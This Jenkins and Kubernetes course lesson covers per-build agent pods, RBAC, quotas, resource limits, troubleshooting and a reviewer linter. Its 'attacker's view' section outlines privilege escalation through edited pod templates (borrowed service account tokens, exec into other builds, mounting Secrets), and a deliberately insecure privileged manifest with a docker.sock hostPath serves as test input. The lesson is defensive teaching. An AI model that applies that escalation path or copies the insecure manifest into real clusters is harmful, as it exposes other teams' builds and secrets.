<p><strong>Kubernetes</strong> is a system that takes a description "I need these containers" and finds machines to run them. You only need the four layers below. How a cluster works is in <a href="/courses/kubernetes/learn?lessonSlug=k8s-0-2-kien-truc">Kubernetes 0.2</a>; pods will be covered in depth in <a href="/courses/kubernetes/learn?lessonSlug=k8s-1-1-pod">Kubernetes 1.1</a>, requests and limits in <a href="/courses/kubernetes/learn?lessonSlug=k8s-6-2-tai-nguyen">Kubernetes 6.2</a>.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">API server (the front door for commands)</span><span class="lz-v">Jenkins calls it to create and delete pods.</span></div>
<div class="lz-layer"><span class="lz-k">Scheduler (the seat allocator)</span><span class="lz-v">Picks a node with room for what the pod <em>requests</em>.</span></div>
<div class="lz-layer"><span class="lz-k">Node (one machine in the cluster)</span><span class="lz-v">Where containers actually run.</span></div>
<div class="lz-layer"><span class="lz-k">Pod in a namespace</span><span class="lz-v">One or more containers with one network address, able to share temporary storage.</span></div>
</div>

<h3>One build, one pod: the whole path</h3>
<p>The <strong>Kubernetes</strong> plugin (a Jenkins extension) adds a "cloud" (a supplier of machines). When a pipeline asks for this kind of agent, no machine is waiting.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Pipeline asks for an agent</span><span class="lz-d">The controller reads <code>agent { kubernetes }</code> and the pod template.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Pod is created</span><span class="lz-d">The plugin calls the API server and adds a container named <code>jnlp</code> running the agent software if you did not declare one.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Scheduling, image pull</span><span class="lz-d">The scheduler picks a node; the node downloads the images.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Agent calls home</span><span class="lz-d">The <code>jnlp</code> container connects <em>back</em> to the controller (inbound, seen in lesson 1.2).</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Stages run</span><span class="lz-d">Commands run in the container you name.</span></div>
<div class="lz-step"><span class="lz-k">6</span><span class="lz-t">Pod is deleted</span><span class="lz-d">The temporary workspace and everything written in the pod go with it (unless you configure retention).</span></div>
</div>
<table>
<thead><tr><th></th><th>Standing agent (lesson 1.2)</th><th>Pod per build</th></tr></thead>
<tbody>
<tr><td>Machine when nobody builds</td><td>Still running</td><td>No pod (the cluster still costs)</td></tr>
<tr><td>Leftovers of the previous build</td><td>Remain in the workspace</td><td>Gone with the pod</td></tr>
<tr><td>Wait at the start</td><td>Almost none</td><td>Create pod, pull images, agent connects</td></tr>
<tr><td>Who chooses the tools</td><td>Whoever manages the machine</td><td>The pod template (usually in the repository)</td></tr>
</tbody>
</table>

<h3>Step-by-step 1: build a small cluster and connect Jenkins to it</h3>
<p>Create <code>jgc-lab/b32</code> with <code>k8s/</code> and <code>ci/</code> inside. First comes the namespace for agents, with its quota (explained in the resources section). File <code>k8s/agent-ns.yaml</code>:</p>
<pre><code class="language-yaml">apiVersion: v1
kind: Namespace
metadata:
  name: jenkins-agents
  labels:
    pod-security.kubernetes.io/enforce: baseline
---
apiVersion: v1
kind: ResourceQuota
metadata:
  name: tran-build
  namespace: jenkins-agents
spec:
  hard:
    pods: "5"
    requests.cpu: "2"
    requests.memory: 4Gi
    limits.memory: 6Gi
---
apiVersion: v1
kind: LimitRange
metadata:
  name: mac-dinh
  namespace: jenkins-agents
spec:
  limits:
    - type: Container
      defaultRequest: { cpu: 100m, memory: 128Mi }
      default: { memory: 256Mi }</code></pre>
<p>Next, an identity for Jenkins. A <strong>ServiceAccount</strong> (an account for software) plus a <strong>Role</strong> (a list of permissions inside one namespace) plus a <strong>RoleBinding</strong> (attaches the role to the account). The permission list follows the plugin's example <code>service-account.yml</code>. Note the placement: the ServiceAccount lives in its own namespace <code>jenkins</code>, while the Role and RoleBinding live in <code>jenkins-agents</code>. An account in one compartment is granted rights in the other, and agent pods cannot borrow it (why: see "The attacker's view"). File <code>k8s/jenkins-rbac.yaml</code>:</p>
<pre><code class="language-yaml">apiVersion: v1
kind: ServiceAccount
metadata:
  name: jenkins
  namespace: jenkins
---
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: jenkins
  namespace: jenkins-agents
rules:
  - apiGroups: [""]
    resources: ["pods"]
    verbs: ["create", "delete", "get", "list", "patch", "update", "watch"]
  - apiGroups: [""]
    resources: ["pods/exec"]
    verbs: ["create", "delete", "get", "list", "patch", "update", "watch"]
  - apiGroups: [""]
    resources: ["pods/log"]
    verbs: ["get", "list", "watch"]
  - apiGroups: [""]
    resources: ["events"]
    verbs: ["watch"]
  - apiGroups: [""]
    resources: ["secrets"]
    verbs: ["get"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: jenkins
  namespace: jenkins-agents
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: Role
  name: jenkins
subjects:
  - kind: ServiceAccount
    name: jenkins
    namespace: jenkins</code></pre>
<p>This role can read Secrets (objects holding secrets) in <code>jenkins-agents</code>, so do not keep application secrets in that namespace. Now create the cluster and collect the three things Jenkins needs (macOS, Linux; on Windows use WSL):</p>
<pre><code class="language-bash">cd jgc-lab/b32
kind create cluster --name jgc
kubectl --context kind-jgc apply -f k8s/agent-ns.yaml
kubectl --context kind-jgc create namespace jenkins
kubectl --context kind-jgc apply -f k8s/jenkins-rbac.yaml

cd ../lab
docker network connect kind "$(docker compose ps -q jenkins)"
docker inspect -f '{{.NetworkSettings.Networks.kind.IPAddress}}' "$(docker compose ps -q jenkins)"

kubectl --context kind-jgc -n jenkins create token jenkins --duration=8h
kubectl --context kind-jgc config view --raw --minify -o jsonpath='{.clusters[0].cluster.certificate-authority-data}' | base64 -d</code></pre>
<p>Install the <strong>Kubernetes</strong> plugin (Manage Jenkins → Plugins). Store the token in a <code>Secret text</code> credential. Then create the cloud: Manage Jenkins → Clouds (older versions: Manage Nodes and Clouds → Configure Clouds) → Kubernetes.</p>
<table>
<thead><tr><th>Field</th><th>Value</th><th>Why</th></tr></thead>
<tbody>
<tr><td>Kubernetes URL</td><td><code>https://jgc-control-plane:6443</code></td><td>The cluster's node container name, reachable because Jenkins joined the <code>kind</code> network.</td></tr>
<tr><td>Kubernetes server certificate key</td><td>the certificate printed by the last command</td><td>So Jenkins knows it is talking to the right cluster.</td></tr>
<tr><td>Kubernetes Namespace</td><td><code>jenkins-agents</code></td><td>Agent pods are born here.</td></tr>
<tr><td>Credentials</td><td>the token credential</td><td>Exactly the permissions of the role above.</td></tr>
<tr><td>Jenkins URL</td><td><code>http://&lt;IP printed by inspect&gt;:8080</code></td><td>The address the <em>pod</em> calls back. <code>localhost</code> there means the pod itself.</td></tr>
<tr><td>WebSocket</td><td>tick it</td><td>The agent connects over HTTP, no extra port 50000 needed.</td></tr>
</tbody>
</table>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine does not use Docker and has no kind or Jenkins) — on your machine you should see:</strong> <code>kind</code> reports the cluster was created; both <code>apply</code> commands and <code>create namespace</code> report each object created; <code>inspect</code> prints an IP address; the <em>Test Connection</em> button in the cloud form reports success. The token expires after the duration you asked for; create a new one then. If the Jenkins container is recreated you must <code>network connect</code> again and the IP may change. On a machine short of RAM, stop lab services you are not using. <strong>Done when:</strong> Test Connection succeeds. Never paste the token into Git or a chat box.</p></div>

<h3>Step-by-step 2: the first pod template for LabFlow</h3>
<p>A pod template is YAML describing the pod, written like a Kubernetes manifest (declaration file). Create <code>ci/pod.yaml</code>:</p>
<pre><code class="language-yaml">apiVersion: v1
kind: Pod
metadata:
  labels:
    app: labflow-ci
spec:
  automountServiceAccountToken: false
  securityContext:
    runAsUser: 1000
  containers:
    - name: jnlp
      resources:
        requests: { cpu: 100m, memory: 256Mi }
        limits: { memory: 512Mi }
    - name: node
      image: node:22-bookworm
      command: ["sleep"]
      args: ["99d"]
      resources:
        requests: { cpu: 500m, memory: 512Mi }
        limits: { memory: 1Gi }
    - name: redis
      image: redis:7.4-alpine
      args: ["--save", "", "--appendonly", "no"]
      resources:
        requests: { cpu: 100m, memory: 64Mi }
        limits: { memory: 128Mi }</code></pre>
<p>Add <code>ci/ping-redis.mjs</code>, a small program that asks Redis "are you alive" and retries a few times:</p>
<pre><code class="language-javascript">import net from 'node:net';

const cong = Number(process.argv[2] ?? 6379);

function thu(lan) {
  const s = net.connect(cong, '127.0.0.1', () =&gt; s.write('PING&#92;r&#92;n'));
  s.once('data', (d) =&gt; {
    console.log(&#96;redis ở 127.0.0.1:&#36;{cong} trả lời &#36;{d.toString().trim()}&#96;);
    s.end();
  });
  s.once('error', (e) =&gt; {
    if (lan &gt;= 10) {
      console.error(&#96;không nối được redis: &#36;{e.code}&#96;);
      process.exit(1);
    }
    setTimeout(() =&gt; thu(lan + 1), 500);
  });
}

thu(1);</code></pre>
<p>And the <code>Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent {
    kubernetes {
      yamlFile 'ci/pod.yaml'
      defaultContainer 'node'
      retries 2
    }
  }
  stages {
    stage('Test') {
      steps {
        sh './ci/test.sh'
      }
    }
    stage('Smoke') {
      steps {
        sh './ci/smoke.sh'
      }
    }
    stage('Redis cung pod') {
      steps {
        sh 'node ci/ping-redis.mjs'
        container('redis') {
          sh 'redis-cli ping'
        }
      }
    }
  }
}</code></pre>
<table>
<thead><tr><th>Line</th><th>In plain words</th></tr></thead>
<tbody>
<tr><td><code>yamlFile 'ci/pod.yaml'</code></td><td>Take the pod from a file in the repository, so it is reviewed with the code. To write it inside the Jenkinsfile use <code>yaml '''…'''</code>.</td></tr>
<tr><td><code>defaultContainer 'node'</code></td><td>Steps with nothing else said run in the <code>node</code> container.</td></tr>
<tr><td><code>retries 2</code></td><td>Lets Jenkins try again when the pod fails for infrastructure reasons. It is not for rerunning red tests until they pass.</td></tr>
<tr><td><code>container('redis') { … }</code></td><td>Commands in this block run in the <code>redis</code> container.</td></tr>
<tr><td><code>command: ["sleep"]</code>, <code>args: ["99d"]</code></td><td>Keeps a tool container alive. With nothing running forever it exits at once and cannot receive commands.</td></tr>
</tbody>
</table>
<p>Put the three files into the LabFlow repository on branch <code>bai-3-2</code>, push, and point the <code>labflow-test</code> job at that branch. The <code>yamlFile</code> form needs the Jenkinsfile to come from Git, which is how that job was set up in lesson 0.1.</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins or cluster) — on your machine you should see:</strong> type <code>kubectl --context kind-jgc -n jenkins-agents get pods -w</code> before starting the build: a pod appears, goes from waiting to running with 3/3 containers ready, then disappears after the build. Console Output contains the pod description, the line "== test LabFlow @", "SMOKE OK", a Redis reply line and <code>PONG</code>. The first run is slower because images are pulled. <strong>Done when:</strong> all three stages are green and no pod remains afterwards.</p></div>

<h3>Several containers in one pod</h3>
<p>The pod above has three containers with three different roles:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">jnlp — the messenger</div><div class="lz-nsub">Runs the agent software and connects to the controller. The plugin adds it with the <code>jenkins/inbound-agent</code> image. We name it only to set resources.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">node — the worker</div><div class="lz-nsub">Sleeps and waits. Jenkins sends commands in when needed.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">redis — the companion service (sidecar)</div><div class="lz-nsub">Runs its own program for tests to call. No <code>sleep</code> here, or Redis would never start.</div></div></div>
</div>
<p>The three share two things. The <strong>workspace</strong>: by default a temporary <code>emptyDir</code> volume (an empty folder born with the pod) mounted into every container, so a file written by <code>node</code> is readable by the others. The <strong>network</strong>: the whole pod has one IP address, so <code>node</code> reaches Redis at <code>127.0.0.1:6379</code>.</p>
<p>Sharing the network also means sharing <em>ports</em>. We act that out on one machine and let <code>ci/ping-redis.mjs</code> question a real <code>redis-server</code>. File <code>02-cung-pod.mjs</code> (needs Redis installed, uses ports 20430–20431):</p>
<pre><code class="language-javascript">import http from 'node:http';
import { spawn, execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const nghe = (cong) =&gt; new Promise((ok, loi) =&gt; {
  const s = http.createServer((q, r) =&gt; r.end('xin chao'));
  s.once('error', loi);
  s.listen(cong, '127.0.0.1', () =&gt; ok(s));
});

console.log('ĐÓNG VAI trên một máy (không phải pod thật): hai "container" dùng chung một mạng');
const a = await nghe(20430);
console.log('container A nghe cổng 20430');
try {
  await nghe(20430);
} catch (e) {
  console.log(&#96;container B cũng nghe cổng 20430: &#36;{e.code}&#96;);
}
console.log(&#96;container B gọi 127.0.0.1:20430: &#36;{await (await fetch('http://127.0.0.1:20430')).text()}&#96;);
a.close();

const redis = spawn('redis-server', ['--port', '20431', '--bind', '127.0.0.1', '--save', '', '--appendonly', 'no'], { stdio: 'ignore' });
try {
  const ping = fileURLToPath(new URL('ci/ping-redis.mjs', import.meta.url));
  process.stdout.write(execFileSync(process.execPath, [ping, '20431'], { timeout: 10000 }));
} finally {
  redis.kill();
}</code></pre>
<p>Run <code>node 02-cung-pod.mjs</code>; output on the authoring machine (macOS arm64, Node 26.8.1):</p>
<div class="out">ĐÓNG VAI trên một máy (không phải pod thật): hai "container" dùng chung một mạng
container A nghe cổng 20430
container B cũng nghe cổng 20430: EADDRINUSE
container B gọi 127.0.0.1:20430: xin chao
redis ở 127.0.0.1:20431 trả lời +PONG</div>
<p>Two programs cannot listen on the same port. The same holds in a pod: if two containers both want port 3000, one fails. Two different <em>pods</em> have different IPs, so parallel builds do not fight over the smoke-test port.</p>
<p>Because <code>redis</code> starts on its own, it may not be ready when the test calls. The retry loop in <code>ping-redis.mjs</code> handles that.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — each container runs as a different user.</strong> The containers write into one workspace. The plugin README warns: different uids (numeric user ids) across containers can make an <code>sh</code> step <em>hang</em> or report <code>Permission denied</code> on files under a <code>durable-…</code> folder. Avoid it: set <code>securityContext.runAsUser</code> at pod level (we use 1000, the default uid of the jenkins user in the agent image) and choose images that work with that uid.</p></div>
<p>Need more tools? Add a container, for example <code>maven:3.9.9-eclipse-temurin-21</code> (it needs <code>sleep</code> too) for a Spring Boot service, then wrap that stage in <code>container('maven')</code>. Do not cram everything into one giant image, and do not add containers "just in case": each one requests resources.</p>

<h3>Resources: what you request decides whether you get a seat</h3>
<p>The <strong>request</strong> is what the scheduler uses to choose a node. The <strong>limit</strong> is the cap while running. Units: <code>500m</code> CPU is half a core; <code>Mi</code> and <code>Gi</code> are power-of-two memory units.</p>
<table>
<thead><tr><th>Situation</th><th>What happens</th><th>What you see</th></tr></thead>
<tbody>
<tr><td>Over the CPU limit</td><td>Throttled (slowed down), not killed for that</td><td>Slow build</td></tr>
<tr><td>Over the RAM limit</td><td>The Linux kernel may kill the process (OOM, out of memory)</td><td>Failed step, often code 137 or <code>OOMKilled</code></td></tr>
<tr><td>No node has room for the request</td><td>Pod waits (<code>Pending</code>)</td><td>Build stalls, pod shows in <code>get pods</code></td></tr>
<tr><td>Over the namespace quota</td><td>The API refuses to create the pod (403)</td><td>Build stalls, <em>no</em> pod at all</td></tr>
</tbody>
</table>
<p>The quota is a <strong>ResourceQuota</strong> (a cap on the whole namespace). When a namespace has a CPU or RAM quota, pods must declare those values, so the <strong>LimitRange</strong> in <code>agent-ns.yaml</code> fills defaults for any container that forgot.</p>
<p>Five builds start together: how many can run? <code>01-tinh-pod.mjs</code> reads the same <code>ci/pod.yaml</code> and <code>agent-ns.yaml</code> and adds them up. Install the YAML library once inside <code>b32</code>: <code>npm install js-yaml@4</code>.</p>
<pre><code class="language-javascript">import fs from 'node:fs';
import yaml from 'js-yaml';

const doc = (t) =&gt; fs.readFileSync(new URL(t, import.meta.url), 'utf8');
const pod = yaml.load(doc('ci/pod.yaml'));
const quota = yaml.loadAll(doc('k8s/agent-ns.yaml')).find((d) =&gt; d.kind === 'ResourceQuota').spec.hard;

const cpu = (v) =&gt; (String(v).endsWith('m') ? parseInt(v) : Number(v) * 1000);
const mem = (v) =&gt; parseInt(v) * (String(v).endsWith('Gi') ? 1024 : 1);

console.log('MÔ PHỎNG (không phải Kubernetes thật) — cộng request/limit và ResourceQuota theo kubernetes.io/docs');
const tong = { 'requests.cpu': 0, 'requests.memory': 0, 'limits.memory': 0 };
for (const c of pod.spec.containers) {
  const { requests: r, limits: l } = c.resources;
  console.log(&#96;  &#36;{c.name.padEnd(6)} request &#36;{r.cpu} CPU, &#36;{r.memory} | limit RAM &#36;{l.memory}&#96;);
  tong['requests.cpu'] += cpu(r.cpu);
  tong['requests.memory'] += mem(r.memory);
  tong['limits.memory'] += mem(l.memory);
}
console.log(&#96;một pod build xin: &#36;{tong['requests.cpu']}m CPU, &#36;{tong['requests.memory']}Mi RAM; trần RAM &#36;{tong['limits.memory']}Mi&#96;);

const duDu = pod.spec.containers.every((c) =&gt;
  ['cpu', 'memory'].every((k) =&gt; c.resources.limits?.[k] &amp;&amp; c.resources.limits[k] === c.resources.requests?.[k]));
console.log(&#96;lớp QoS: &#36;{duDu ? 'Guaranteed' : 'Burstable'}&#96;);

const tran = {
  pods: Number(quota.pods),
  'requests.cpu': cpu(quota['requests.cpu']),
  'requests.memory': mem(quota['requests.memory']),
  'limits.memory': mem(quota['limits.memory']),
};
const dung = { pods: 0, 'requests.cpu': 0, 'requests.memory': 0, 'limits.memory': 0 };
console.log('--- 5 build bấm cùng lúc, chưa build nào xong');
for (let so = 1; so &lt;= 5; so++) {
  const them = { pods: 1, ...tong };
  const vuot = Object.keys(tran).filter((k) =&gt; dung[k] + them[k] &gt; tran[k]);
  if (vuot.length) {
    console.log(&#96;build #&#36;{so}: API từ chối tạo pod (403), vượt &#36;{vuot.join(', ')}&#96;);
    continue;
  }
  for (const k of Object.keys(tran)) dung[k] += them[k];
  console.log(&#96;build #&#36;{so}: tạo được pod (đã giữ &#36;{dung['requests.cpu']}m/&#36;{tran['requests.cpu']}m CPU)&#96;);
}</code></pre>
<p><code>node 01-tinh-pod.mjs</code> (the program prints Vietnamese):</p>
<div class="out">MÔ PHỎNG (không phải Kubernetes thật) — cộng request/limit và ResourceQuota theo kubernetes.io/docs
  jnlp   request 100m CPU, 256Mi | limit RAM 512Mi
  node   request 500m CPU, 512Mi | limit RAM 1Gi
  redis  request 100m CPU, 64Mi | limit RAM 128Mi
một pod build xin: 700m CPU, 832Mi RAM; trần RAM 1664Mi
lớp QoS: Burstable
--- 5 build bấm cùng lúc, chưa build nào xong
build #1: tạo được pod (đã giữ 700m/2000m CPU)
build #2: tạo được pod (đã giữ 1400m/2000m CPU)
build #3: API từ chối tạo pod (403), vượt requests.cpu
build #4: API từ chối tạo pod (403), vượt requests.cpu
build #5: API từ chối tạo pod (403), vượt requests.cpu</div>
<p>About the <code>lớp QoS</code> (QoS class) line in the output: <strong>QoS</strong> (Quality of Service) is a priority class Kubernetes gives each pod, used when a node runs short of resources; broadly, a lower class is evicted sooner. <code>Guaranteed</code> (highest): <em>every</em> container has requests equal to limits for both CPU and RAM. <code>BestEffort</code> (lowest): no container declares any request or limit. Everything else is <code>Burstable</code> (in between), like this pod: it declares values, but has no CPU limit and its RAM limit is above the request.</p>
<table>
<thead><tr><th>Example, applied to every container</th><th>Class</th></tr></thead>
<tbody>
<tr><td>request and limit both <code>500m</code> CPU, <code>1Gi</code> RAM</td><td><code>Guaranteed</code></td></tr>
<tr><td>request <code>500m</code> CPU, <code>512Mi</code> RAM; RAM limit <code>1Gi</code></td><td><code>Burstable</code></td></tr>
<tr><td>no <code>resources</code> block</td><td><code>BestEffort</code></td></tr>
</tbody>
</table>
<p>The simulation keeps three rules: add up per container, the quota counts the namespace total, over the cap means refusal. It <strong>ignores</strong>: free room on nodes, init containers (ones that run first), other pods in the namespace, and how the plugin retries. Result: only two pods run at once and the bottleneck is <code>requests.cpu</code>. For more concurrent builds, lower the request to what you actually measured or ask for a bigger quota; pressing the button again does nothing.</p>
<p><code>kubectl</code> can generate sample YAML to compare by eye with the file you wrote; this command does not check your file. It builds the YAML from command-line arguments, sends it nowhere (<code>--dry-run=client</code>) and never reads <code>k8s/agent-ns.yaml</code>. File <code>04-kubectl.sh</code>, run with <code>bash 04-kubectl.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
set -euo pipefail
export KUBECONFIG=/dev/null
kubectl create namespace jenkins-agents --dry-run=client -o yaml
echo "---"
kubectl create quota tran-build -n jenkins-agents &#92;
  --hard=pods=5,requests.cpu=2,requests.memory=4Gi,limits.memory=6Gi &#92;
  --dry-run=client -o yaml</code></pre>
<div class="out">apiVersion: v1
kind: Namespace
metadata:
  name: jenkins-agents
spec: {}
status: {}
---
apiVersion: v1
kind: ResourceQuota
metadata:
  name: tran-build
  namespace: jenkins-agents
spec:
  hard:
    limits.memory: 6Gi
    pods: "5"
    requests.cpu: "2"
    requests.memory: 4Gi
status: {}</div>
<p>The line <code>export KUBECONFIG=/dev/null</code> guarantees the command touches no cluster you are logged into. Compare the two: the names, the namespace and the four <code>hard</code> lines of the quota should match your file. The Pod Security label and the LimitRange are absent from the output because the command was not asked to generate them.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — declaring no resources "to keep it simple".</strong> A pod with neither requests nor limits is in the <code>BestEffort</code> class: the scheduler reserves nothing for it, and when a node runs short of memory it is among the first candidates for eviction. Builds fail at random and pass on retry. Instead, set requests from real measurements, set a RAM limit, and tune from there.</p></div>

<h3>What disappears with the pod</h3>
<ul>
<li><strong>The npm/Maven cache.</strong> The temporary volume dies with the pod, so every build downloads again. To keep it, mount a PVC (a claim for durable disk) or run a package proxy near the cluster. Storage in a cluster will be covered in <a href="/courses/kubernetes/learn?lessonSlug=k8s-5-1-volume">Kubernetes 5.1</a>.</li>
<li><strong>The crime scene.</strong> Save test reports and files you want to inspect in a <code>post</code> block (lesson 2.5). Pod templates have a <code>podRetention</code> field taking values such as <code>never()</code>, <code>onFailure()</code>, <code>always()</code>; set it on a shared template while investigating, then put it back.</li>
<li><strong>Shared templates.</strong> An administrator defines a pod template in the cloud settings; a Jenkinsfile inherits it with <code>inheritFrom 'ten-mau'</code> and writes only the differences. Per the README, declarative pipelines do <em>not</em> inherit a parent template implicitly, and <code>yamlMergeStrategy</code> defaults to <code>override()</code>.</li>
</ul>

<h3>The attacker's view: a pod template is a permission</h3>
<p>Whoever can edit the Jenkinsfile or <code>ci/pod.yaml</code> can write any pod they like. If the cluster does not refuse, they ask for <code>privileged</code> mode or a <code>hostPath</code> (mounting the node's own disk) and reach the machine running other teams' builds. There are three barriers:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Barrier 1</span><span class="lz-t">The cluster refuses</span><span class="lz-d">The label <code>pod-security.kubernetes.io/enforce: baseline</code> on the namespace forbids privileged containers and hostPath. This is the main barrier: pipeline authors cannot switch it off.</span></div>
<div class="lz-step"><span class="lz-k">Barrier 2</span><span class="lz-t">No key within reach</span><span class="lz-d">The privileged account lives outside the agent namespace. <code>automountServiceAccountToken: false</code> adds a guard against accidents.</span></div>
<div class="lz-step"><span class="lz-k">Barrier 3</span><span class="lz-t">A reviewer</span><span class="lz-d">Read every pod template change as code.</span></div>
</div>
<p>Read barrier 2 correctly. The line <code>automountServiceAccountToken: false</code> <strong>only guards against accidents, not against someone acting on purpose</strong>: whoever can edit <code>ci/pod.yaml</code> can delete it or set it to <code>true</code>. A pod can only use a ServiceAccount from <em>its own namespace</em>. Suppose the <code>jenkins</code> account sat inside <code>jenkins-agents</code>:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Edit pod.yaml</span><span class="lz-d">Add <code>serviceAccountName: jenkins</code> and <code>automountServiceAccountToken: true</code>. Baseline forbids neither line.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">The pod holds the token</span><span class="lz-d">Build code can read a token allowed to create and exec into pods and to read Secrets.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Into another build</span><span class="lz-d">Exec into a pod that is building someone else's code.</span></div>
</div>
<p>That is why the account lives in the <code>jenkins</code> namespace: <code>jenkins-agents</code> has no account of that name to borrow. The plugin README requires that agent pods not run with a service account that has permissions on their own namespace; you meet this by <em>granting nothing</em> to any account in <code>jenkins-agents</code>, <code>default</code> included. What remains: that person <strong>can still mount every Secret in the agent namespace</strong> by naming it in the pod template (as a volume or environment variable), with no token and no RBAC permission for the pod. So treat every Secret in <code>jenkins-agents</code> as readable by anyone who can edit the pipeline.</p>
<p>A reminder program for reviewers, <code>03-soi-pod.mjs</code>:</p>
<pre><code class="language-javascript">import fs from 'node:fs';
import yaml from 'js-yaml';

let tong = 0;
for (const tep of process.argv.slice(2)) {
  const { spec } = yaml.load(fs.readFileSync(tep, 'utf8'));
  const loi = [];
  if (spec.automountServiceAccountToken !== false) loi.push('pod: chưa tắt automountServiceAccountToken');
  for (const v of spec.volumes ?? []) if (v.hostPath) loi.push(&#96;pod: hostPath &#36;{v.hostPath.path} (ổ đĩa của node)&#96;);
  for (const c of spec.containers) {
    const bao = (y) =&gt; loi.push(&#96;&#36;{c.name}: &#36;{y}&#96;);
    if (!c.resources?.requests || !c.resources?.limits?.memory) bao('thiếu request hoặc limit RAM');
    if (c.securityContext?.privileged) bao('privileged');
    if (c.name === 'jnlp') {
      if (c.command || c.args) bao('ghi đè command/args của container agent');
      continue;
    }
    if (!c.image.includes(':') || c.image.endsWith(':latest')) bao(&#96;ảnh "&#36;{c.image}" không ghim phiên bản&#96;);
    if (/^(node|maven)&#92;b/.test(c.image) &amp;&amp; !c.command) bao('ảnh công cụ không có command giữ container sống');
  }
  console.log(&#96;== &#36;{tep}: &#36;{loi.length} chỗ cần hỏi lại&#96;);
  for (const l of loi) console.log(&#96;  &#36;{l}&#96;);
  tong += loi.length;
}
process.exitCode = tong ? 1 : 0;</code></pre>
<p><code>pod-xau.yaml</code> collects the bad habits:</p>
<pre><code class="language-yaml">apiVersion: v1
kind: Pod
spec:
  containers:
    - name: jnlp
      command: ["sleep"]
      args: ["99d"]
    - name: node
      image: node
      securityContext:
        privileged: true
      volumeMounts:
        - { name: sock, mountPath: /var/run/docker.sock }
  volumes:
    - name: sock
      hostPath: { path: /var/run/docker.sock }</code></pre>
<p><code>node 03-soi-pod.mjs ci/pod.yaml pod-xau.yaml</code> (messages are in Vietnamese; each line names the container and the problem):</p>
<div class="out">== ci/pod.yaml: 0 chỗ cần hỏi lại
== pod-xau.yaml: 8 chỗ cần hỏi lại
  pod: chưa tắt automountServiceAccountToken
  pod: hostPath /var/run/docker.sock (ổ đĩa của node)
  jnlp: thiếu request hoặc limit RAM
  jnlp: ghi đè command/args của container agent
  node: thiếu request hoặc limit RAM
  node: privileged
  node: ảnh "node" không ghim phiên bản
  node: ảnh công cụ không có command giữ container sống</div>
<p>It checks one file against a few home-made rules. It cannot see inherited templates or YAML written inside a Jenkinsfile, so it does not replace the barrier in the cluster. The lesson's YAML files were also parsed with js-yaml and the shell script checked with shellcheck:</p>
<div class="out">ci/pod.yaml: Pod
k8s/agent-ns.yaml: Namespace, ResourceQuota, LimitRange
k8s/jenkins-rbac.yaml: ServiceAccount, Role, RoleBinding
shellcheck 04-kubectl.sh: 0 cảnh báo</div>
<p>The controller, meanwhile, holds the token that creates pods. CVE-2024-23897 (Jenkins Security Advisory of 24 January 2024) allowed reading arbitrary files on the controller through the CLI. Lesson: update the controller when advisories appear, and give that token one namespace, not the whole cluster. Isolating untrusted builds continues in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">lesson 3.3</a>.</p>

<h3>Build stalled or red: where to look first</h3>
<p>Back to "stuck for 15 minutes". Walk the six-step path above: was the pod created, was it scheduled, did the agent call home.</p>
<pre><code class="language-bash">kubectl --context kind-jgc -n jenkins-agents get pods
kubectl --context kind-jgc -n jenkins-agents describe pod &lt;ten-pod&gt;
kubectl --context kind-jgc -n jenkins-agents logs &lt;ten-pod&gt; -c jnlp
kubectl --context kind-jgc -n jenkins-agents get events --sort-by=.lastTimestamp
kubectl --context kind-jgc -n jenkins-agents describe resourcequota
(cd ../lab &amp;&amp; docker compose logs jenkins) | grep -iE 'exceeded quota|forbidden|violates PodSecurity'</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no cluster) — on your machine you should see:</strong> if the pod still exists, <code>describe pod</code> ends with an Events section explaining why it is not running; <code>logs -c jnlp</code> shows whether the agent managed to connect; <code>describe resourcequota</code> shows used and hard columns. If there is <em>no pod at all</em> because the API refused it (quota, Pod Security), the 403 goes only to the caller, Jenkins, and <code>get events</code> has nothing to show: read Console Output and the controller log (last command), looking for <code>exceeded quota</code> or <code>forbidden</code>. <strong>Done when:</strong> you can point to which of the six steps the build is stuck at.</p></div>
<table>
<thead><tr><th>You see</th><th>Often caused by</th><th>Try</th></tr></thead>
<tbody>
<tr><td>No pod at all</td><td>Over quota (<code>exceeded quota</code>); refused by Pod Security (<code>violates PodSecurity</code>); missing permission (<code>forbidden</code>); the cloud cannot connect</td><td>Console Output and controller log; <code>describe resourcequota</code>; Test Connection</td></tr>
<tr><td><code>Pending</code></td><td>No node fits the request</td><td>Events section of <code>describe pod</code></td></tr>
<tr><td><code>ImagePullBackOff</code></td><td>Wrong image name/tag, no registry access</td><td>Check the <code>image</code> line. If the pod is already deleted, read Console Output or <code>get events --sort-by=.lastTimestamp</code></td></tr>
<tr><td>Pod runs, build still waits for an agent</td><td>Agent cannot call back to Jenkins</td><td>Jenkins URL, WebSocket, <code>logs -c jnlp</code></td></tr>
<tr><td><code>node</code> container exits at once</td><td>Missing <code>command: sleep</code></td><td>Review the pod template</td></tr>
